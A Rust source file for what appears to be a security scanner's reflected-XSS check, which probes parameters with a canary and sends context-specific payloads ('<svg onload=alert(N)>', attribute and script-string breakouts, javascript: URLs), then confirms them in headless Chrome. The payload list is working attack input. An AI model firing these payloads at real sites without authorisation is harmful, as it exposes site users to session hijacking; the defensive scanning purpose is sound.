//! Reflected XSS, confirmed by execution in headless Chrome.
//!
//! 1. A harmless alphanumeric canary finds where (and in which HTML/JS
//!    context) each parameter is reflected.
//! 2. Context-specific payloads are sent; only those reflected byte-for-byte
//!    go further.
//! 3. The request is replayed in headless Chrome. The payload calls
//!    `alert(<unique number>)`; the finding is confirmed only if that exact
//!    call is observed. Without Chrome the candidate is reported as
//!    unverified and never counted as proven.

pub mod context;

use super::{Check, ScanContext};
use crate::finding::{Confidence, Finding, Location, Severity};
use crate::http::{Request, Response};
use crate::sitemap::InjectionPoint;
use async_trait::async_trait;
use context::{Context, find_contexts};

pub struct ReflectedXss;

/// Browser checks per injection point, at most.
const MAX_VERIFICATIONS: usize = 4;

#[async_trait]
impl Check for ReflectedXss {
    fn id(&self) -> &'static str {
        "xss"
    }
    fn name(&self) -> &'static str {
        "Reflected XSS"
    }
    fn description(&self) -> &'static str {
        "Context-aware reflected XSS, confirmed by payload execution in headless Chrome"
    }

    async fn run(&self, ctx: &ScanContext) -> anyhow::Result<()> {
        let points = ctx.injection_points();
        ctx.progress.add_work(points.len() as u64);
        for ip in points {
            test_point(ctx, ip).await;
            ctx.progress.done(1);
        }
        if let Some(reason) = ctx.browser.launch_error().await {
            ctx.events.warn(format!(
                "headless Chrome unavailable, XSS candidates stay unverified: {reason}"
            ));
        }
        Ok(())
    }
}

/// A payload for a context, with `{N}` standing for the marker number.
struct Payload {
    template: &'static str,
    /// Executes only on user interaction (a click on a `javascript:` link).
    needs_click: bool,
}

const fn p(template: &'static str) -> Payload {
    Payload {
        template,
        needs_click: false,
    }
}

fn payloads_for(c: &Context) -> Vec<Payload> {
    let mut v = match c {
        Context::HtmlText => vec![
            p("<svg onload=alert({N})>"),
            p("<img src=x onerror=alert({N})>"),
            p("<details open ontoggle=alert({N})>"),
        ],
        Context::RawText { tag } => match tag.as_str() {
            "textarea" => vec![p("</textarea><svg onload=alert({N})>")],
            "title" => vec![p("</title><svg onload=alert({N})>")],
            "style" => vec![p("</style><svg onload=alert({N})>")],
            "noscript" => vec![p("</noscript><svg onload=alert({N})>")],
            "xmp" => vec![p("</xmp><svg onload=alert({N})>")],
            "noembed" => vec![p("</noembed><svg onload=alert({N})>")],
            _ => vec![p("</iframe><svg onload=alert({N})>")],
        },
        Context::Comment => vec![
            p("--><svg onload=alert({N})>"),
            p("--!><svg onload=alert({N})>"),
        ],
        Context::AttrQuoted { quote: '"', .. } => vec![
            p("\"><svg onload=alert({N})>"),
            p("\" autofocus onfocus=alert({N}) x=\""),
        ],
        Context::AttrQuoted { .. } => vec![
            p("'><svg onload=alert({N})>"),
            p("' autofocus onfocus=alert({N}) x='"),
        ],
        Context::AttrUnquoted { .. } => vec![
            p("><svg onload=alert({N})>"),
            p("x autofocus onfocus=alert({N}) "),
        ],
        Context::TagInner => vec![
            p("><svg onload=alert({N})>"),
            p(" autofocus onfocus=alert({N}) "),
        ],
        Context::ScriptString { quote: '`' } => vec![
            p("${alert({N})}"),
            p("`;alert({N});//"),
            p("</script><svg onload=alert({N})>"),
        ],
        Context::ScriptString { quote: '"' } => vec![
            p("\";alert({N});//"),
            p("\"-alert({N})-\""),
            p("</script><svg onload=alert({N})>"),
        ],
        Context::ScriptString { .. } => vec![
            p("';alert({N});//"),
            p("'-alert({N})-'"),
            p("</script><svg onload=alert({N})>"),
        ],
        Context::ScriptCode => vec![
            p(";alert({N});//"),
            p("alert({N})"),
            p("</script><svg onload=alert({N})>"),
        ],
    };
    if c.is_url_attr() {
        v.insert(
            0,
            Payload {
                template: "javascript:alert({N})",
                needs_click: true,
            },
        );
    }
    v
}

/// Offset of the payload if it is reflected byte-for-byte *and* its
/// `alert(N)` call lands somewhere a browser would run it (an event handler,
/// script code, a template expression or a `javascript:` URL). A payload
/// that is reflected but neutralised, e.g. inside an escaped JS string,
/// never reaches the browser stage.
fn lands_executable(resp: &Response, payload: &str, marker: &str) -> Option<usize> {
    if !resp.is_html() {
        return None;
    }
    let body = &resp.body;
    let pos = body.find(payload)?;
    let call = format!("alert({marker})");
    let mut from = 0;
    while let Some(rel) = body[from..].find(&call) {
        let at = from + rel;
        from = at + call.len();
        let before = &body[..at];
        let executable = match context::context_of(body, at) {
            Context::ScriptCode => true,
            Context::AttrQuoted { attr, .. } | Context::AttrUnquoted { attr, .. }
                if attr.starts_with("on") =>
            {
                true
            }
            Context::ScriptString { quote: '`' } => before.ends_with("${"),
            Context::AttrQuoted { attr, .. } | Context::AttrUnquoted { attr, .. } => {
                matches!(
                    attr.as_str(),
                    "href" | "src" | "action" | "formaction" | "data" | "xlink:href"
                ) && before.ends_with("javascript:")
                    && (before.ends_with("=\"javascript:")
                        || before.ends_with("='javascript:")
                        || before.ends_with("=javascript:"))
            }
            _ => false,
        };
        if executable {
            return Some(pos);
        }
    }
    None
}

async fn test_point(ctx: &ScanContext, ip: &InjectionPoint) {
    let canary = crate::util::token("msx", 8);
    let Ok(resp) = ctx.client.send(&ip.request(&canary)).await else {
        return;
    };
    if !resp.is_html() {
        return;
    }
    let contexts = find_contexts(&resp.body, &canary);
    if contexts.is_empty() {
        return;
    }

    let mut verifications = 0;
    let mut first_unverified: Option<(Context, Request, String, Response)> = None;
    for c in &contexts {
        for pl in payloads_for(c) {
            let marker = crate::util::number(9).to_string();
            let payload = pl.template.replace("{N}", &marker);
            let req = ip.request(&payload);
            let Ok(resp) = ctx.client.send(&req).await else {
                continue;
            };
            let Some(pos) = lands_executable(&resp, &payload, &marker) else {
                continue;
            };
            // Reflected unencoded in an executable context: prove it.
            if verifications >= MAX_VERIFICATIONS {
                break;
            }
            match ctx.browser.verify(&req, &marker, pl.needs_click).await {
                Some(v) => {
                    verifications += 1;
                    if v.executed {
                        ctx.report(confirmed(
                            ctx,
                            ip,
                            c,
                            &req,
                            &payload,
                            &marker,
                            pl.needs_click,
                            &resp,
                            pos,
                        ));
                        return;
                    }
                }
                None => {
                    if first_unverified.is_none() {
                        first_unverified = Some((c.clone(), req, payload, resp));
                    }
                    // No browser: one candidate per context is enough.
                    break;
                }
            }
        }
    }
    if let Some((c, req, payload, resp)) = first_unverified {
        let pos = resp.body.find(&payload).unwrap_or(0);
        ctx.report(unverified(ctx, ip, &c, &req, &payload, &resp, pos));
    }
}

fn location(ip: &InjectionPoint, req: &Request) -> Location {
    Location {
        url: req.url.to_string(),
        method: req.method.clone(),
        parameter: Some(ip.name().to_string()),
    }
}

#[allow(clippy::too_many_arguments)]
fn confirmed(
    ctx: &ScanContext,
    ip: &InjectionPoint,
    c: &Context,
    req: &Request,
    payload: &str,
    marker: &str,
    needs_click: bool,
    resp: &Response,
    pos: usize,
) -> Finding {
    let how = if needs_click {
        "when the injected link is clicked"
    } else {
        "on page load, without user interaction"
    };
    Finding::builder("xss.reflected", format!("Reflected XSS in `{}`", ip.name()), location(ip, req))
        .severity(if needs_click { Severity::Medium } else { Severity::High })
        .confidence(Confidence::Confirmed)
        .summary(format!(
            "Payload `{payload}` executed in headless Chrome {how}: alert({marker}) was called."
        ))
        .observe(format!("parameter `{}` is reflected unencoded in {}", ip.name(), c.describe()))
        .observe(format!("{} {} → {} with the payload in the HTML", req.method, req.url, resp.status))
        .observe(format!("headless Chrome loaded the response and recorded alert({marker})"))
        .excerpt(crate::util::excerpt_around(&resp.body, pos, 80))
        .description("User input is written into the page without output encoding, so an attacker can run JavaScript in a victim's session by sending them a crafted link.")
        .remediation("Encode output for its context (HTML, attribute, JavaScript), prefer templating that escapes by default, and add a strict Content-Security-Policy.")
        .curl(ctx.client.curl(req))
        .cwe(79)
        .reference("https://owasp.org/www-community/attacks/xss/")
        .build()
}

fn unverified(
    ctx: &ScanContext,
    ip: &InjectionPoint,
    c: &Context,
    req: &Request,
    payload: &str,
    resp: &Response,
    pos: usize,
) -> Finding {
    Finding::builder("xss.reflected", format!("Possible reflected XSS in `{}` (not executed)", ip.name()), location(ip, req))
        .severity(Severity::High)
        .confidence(Confidence::Unverified)
        .summary(format!(
            "Payload `{payload}` is reflected unencoded in {}, but execution was not verified because headless Chrome was unavailable.",
            c.describe()
        ))
        .observe(format!("{} {} → {}", req.method, req.url, resp.status))
        .excerpt(crate::util::excerpt_around(&resp.body, pos, 80))
        .description("The payload comes back byte-for-byte in an executable position. Install Chrome/Chromium (or pass --chrome) to let msscan prove or dismiss it.")
        .remediation("Encode output for its context and add a strict Content-Security-Policy.")
        .curl(ctx.client.curl(req))
        .cwe(79)
        .build()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn every_context_has_payloads_with_marker() {
        let contexts = [
            Context::HtmlText,
            Context::RawText {
                tag: "textarea".into(),
            },
            Context::Comment,
            Context::AttrQuoted {
                attr: "value".into(),
                quote: '"',
                at_start: true,
            },
            Context::AttrQuoted {
                attr: "value".into(),
                quote: '\'',
                at_start: false,
            },
            Context::AttrUnquoted {
                attr: "value".into(),
                at_start: true,
            },
            Context::TagInner,
            Context::ScriptString { quote: '\'' },
            Context::ScriptString { quote: '"' },
            Context::ScriptString { quote: '`' },
            Context::ScriptCode,
        ];
        for c in contexts {
            let ps = payloads_for(&c);
            assert!(!ps.is_empty());
            assert!(
                ps.iter().all(|p| p.template.contains("alert({N})")),
                "{c:?}"
            );
        }
        let href = Context::AttrQuoted {
            attr: "href".into(),
            quote: '"',
            at_start: true,
        };
        assert!(payloads_for(&href)[0].needs_click);
    }

    fn resp(body: &str) -> Response {
        let mut headers = reqwest::header::HeaderMap::new();
        headers.insert("content-type", "text/html".parse().unwrap());
        Response {
            status: 200,
            headers,
            body: body.into(),
            url: url::Url::parse("http://a.test/").unwrap(),
            elapsed: std::time::Duration::ZERO,
        }
    }

    #[test]
    fn executable_landing() {
        let ok = |tpl: &str, payload: &str| {
            lands_executable(&resp(&tpl.replace('@', payload)), payload, "7").is_some()
        };
        assert!(ok("<p>@</p>", "<svg onload=alert(7)>"));
        assert!(ok(
            "<input value=\"@\">",
            "\" autofocus onfocus=alert(7) x=\""
        ));
        assert!(ok("<script>var a='@';</script>", "';alert(7);//"));
        assert!(ok("<script>var a=`@`;</script>", "${alert(7)}"));
        assert!(ok("<a href=\"@\">x</a>", "javascript:alert(7)"));
        // JSON-escaped into a string: the quote does not break out.
        assert!(!ok("<script>var a=\"\\@\";</script>", "\";alert(7);//"));
        // Inside a textarea nothing runs.
        assert!(!ok("<textarea>@</textarea>", "<svg onload=alert(7)>"));
        // Text, not a URL attribute.
        assert!(!ok("<p>@</p>", "javascript:alert(7)"));
    }

    #[test]
    fn payloads_land_in_the_intended_context() {
        // After injection, the marker call must sit in executable HTML, not inside
        // the original string/attribute.
        let cases = [
            ("<p>@</p>", "<svg onload=alert(1)>"),
            (r#"<input value="@">"#, "\"><svg onload=alert(1)>"),
            ("<script>var a='@';</script>", "';alert(1);//"),
        ];
        for (tpl, payload) in cases {
            let html = tpl.replace('@', payload);
            let ctxs = find_contexts(&html, "alert(1)");
            assert!(
                ctxs.iter().any(|c| matches!(
                    c,
                    Context::TagInner | Context::AttrUnquoted { .. } | Context::ScriptCode
                )),
                "{html}: {ctxs:?}"
            );
        }
    }
}
